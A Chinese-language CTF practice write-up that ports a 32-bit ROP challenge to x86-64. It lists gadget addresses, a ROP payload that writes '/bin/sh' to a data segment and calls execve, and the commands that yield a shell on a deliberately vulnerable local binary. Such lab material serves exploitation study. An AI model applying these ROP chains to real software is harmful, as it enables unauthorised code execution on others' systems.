# CTF-wiki 选做题：write432 → write4（x86-64 适配）

## 题目来源

CTF-wiki x86 medium ROP 的 `write432` 思路：目标没有现成 `/bin/sh` 字符串，需要构造 ROP 把 `"/bin/sh"` 写入可写数据段，再执行 `execve("/bin/sh", 0, 0)`。

## 64 位适配（write4）

32 位写法为 `pop ecx; pop edx; ret` + `mov [ecx], edx; ret`，分两次各写 4 字节，最后 `int 0x80`（eax=11）。

64 位改为：

- 用 `pop rdi; ret` + `pop rsi; ret` + `mov qword ptr [rdi], rsi; ret` 一次写入 8 字节 `"/bin/sh\x00"`；
- 用 `syscall`（rax=59，execve）执行，参数 rdi=filename、rsi=argv=0、rdx=envp=0。

## 本地目标

- `target.c`：`gets` 溢出入口 + 全局可写数组 `char data[0x40]`。
- 返回地址偏移：`0x60 + 8 = 0x68`。
- 关闭 PIE、开启 NX、无 canary。

## Gadget 与地址

`src/ctfwiki_write432/gadgets.c` 的 `useful_gadgets()` 提供所需 gadget，脚本自动搜索：

| gadget | 地址 | 反汇编 |
| --- | --- | --- |
| rax（`pop rax ; ret`） | `0x400584` | `mov %esp,%ebp; pop %rax; ret` |
| rdi | `0x400588` | `pop %rdi; ret` |
| rsi | `0x40058a` | `pop %rsi; ret` |
| rdx | `0x40058c` | `pop %rdx; ret` |
| mov | `0x40058e` | `mov %rsi,(%rdi); ret` |
| syscall | `0x400592` | `syscall; pop %rbp; ret` |
| `data` | `0x601060` | 全局可写数组 |

## Payload

```text
padding(0x68)
+ pop rdi; ret + data
+ pop rsi; ret + 0x0068732f6e69622f   # "/bin/sh\0" 小端
+ mov qword ptr [rdi], rsi; ret
+ pop rax; ret + 59
+ pop rdi; ret + data
+ pop rsi; ret + 0
+ pop rdx; ret + 0
+ syscall
```

## 运行（已验证 2026-12-04）

```bash
make -C src/ctfwiki_write432 clean all
.venv/bin/python src/ctfwiki_write432/exploit.py src/ctfwiki_write432/target
```

取得 shell，`id` 输出 `uid=636598(yuxin21)`。